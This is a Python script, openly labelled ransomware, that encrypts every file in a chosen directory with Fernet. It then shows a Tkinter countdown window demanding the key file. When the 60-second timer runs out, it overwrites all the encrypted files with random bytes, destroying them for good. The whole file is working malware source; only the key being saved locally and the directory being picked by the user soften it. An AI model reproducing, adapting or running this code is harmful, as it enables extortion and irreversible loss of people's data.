import os
import time
import threading
import tkinter as tk
from tkinter import filedialog, messagebox
from cryptography.fernet import Fernet

def generate_key():
    key = Fernet.generate_key()
    with open("encryption_key.txt", "wb") as key_file:
        key_file.write(key)
    return key

def encrypt_file(file_path, key):
    fernet = Fernet(key)
    with open(file_path, "rb") as file:
        plaintext = file.read()
    encrypted_data = fernet.encrypt(plaintext)
    with open(file_path, "wb") as file:
        file.write(encrypted_data)

def corrupt_file(file_path):
    """Overwrite file with random garbage data to permanently destroy it."""
    try:
        file_size = os.path.getsize(file_path)
        corrupt_data = os.urandom(file_size)
        with open(file_path, "wb") as file:
            file.write(corrupt_data)
    except Exception as e:
        print(f"Failed to corrupt {file_path}: {e}")

def corrupt_all_files(file_list):
    """Permanently corrupt all encrypted files."""
    for file_path in file_list:
        if os.path.isfile(file_path):
            corrupt_file(file_path)
    print("\n[!!!] TIMER EXPIRED - All files have been permanently corrupted.")

def decrypt_file(file_path, key):
    try:
        fernet = Fernet(key)
        with open(file_path, "rb") as file:
            encrypted_data = file.read()
        decrypted_data = fernet.decrypt(encrypted_data)
        with open(file_path, "wb") as file:
            file.write(decrypted_data)
        return True
    except Exception:
        return False

def decrypt_all_files(file_list, key):
    """Attempt to decrypt all encrypted files."""
    success_count = 0
    for file_path in file_list:
        if decrypt_file(file_path, key):
            success_count += 1
    return success_count

def recovery_mode(file_list, timer_seconds=60):
    """Interactive recovery window with timer countdown."""
    def attempt_decryption():
        key_file_path = filedialog.askopenfilename(
            title="Select the encryption key file",
            filetypes=[("Text files", "*.txt"), ("All files", "*.*")]
        )
        if key_file_path:
            try:
                with open(key_file_path, "rb") as kf:
                    key = kf.read()
                success = decrypt_all_files(file_list, key)
                if success > 0:
                    messagebox.showinfo("Success", f"Decrypted {success} file(s).")
                    root.destroy()
                    return True
                else:
                    messagebox.showerror("Error", "Invalid key or decryption failed.")
            except Exception as e:
                messagebox.showerror("Error", f"Failed to read key file: {e}")
        return False

    def update_timer(remaining):
        if remaining > 0:
            timer_label.config(text=f"Time remaining: {remaining} seconds")
            root.after(1000, update_timer, remaining - 1)
        else:
            timer_label.config(text="TIME EXPIRED - Files corrupted!")
            root.after(500, lambda: corrupt_all_files(file_list))
            root.after(1000, root.destroy)

    root = tk.Tk()
    root.title("Ransomware Recovery")
    root.geometry("400x200")

    label = tk.Label(root, text="Your files have been encrypted!", font=("Arial", 12))
    label.pack(pady=10)

    warning = tk.Label(root, text=f"Files will be permanently corrupted in {timer_seconds} seconds if not decrypted.", fg="red")
    warning.pack(pady=5)

    timer_label = tk.Label(root, text="", font=("Arial", 10))
    timer_label.pack(pady=5)

    decrypt_btn = tk.Button(root, text="Select Decryption Key", command=attempt_decryption, bg="lightblue")
    decrypt_btn.pack(pady=10)

    root.after(1000, update_timer, timer_seconds - 1)
    root.mainloop()

def ransomware_attack():
    key = generate_key()

    root = tk.Tk()
    root.withdraw()
    target_directory = filedialog.askdirectory(title="Select Target Directory")

    if not target_directory:
        print("No directory selected. Exiting.")
        return

    with open("encryption_key.txt", "rb") as key_file:
        key = key_file.read()

    encrypted_files = []
    for filename in os.listdir(target_directory):
        file_path = os.path.join(target_directory, filename)
        if os.path.isfile(file_path):
            encrypt_file(file_path, key)
            encrypted_files.append(file_path)

    print(f"Encrypted {len(encrypted_files)} files in: {target_directory}")
    print("Your files have been encrypted. Decrypt within 60 seconds or they will be permanently corrupted.")
    print("Your unique encryption key has been saved in 'encryption_key.txt'. Keep it safe.")

    # Launch recovery GUI with 60-second timer
    recovery_mode(encrypted_files, timer_seconds=60)

if __name__ == "__main__":
    ransomware_attack()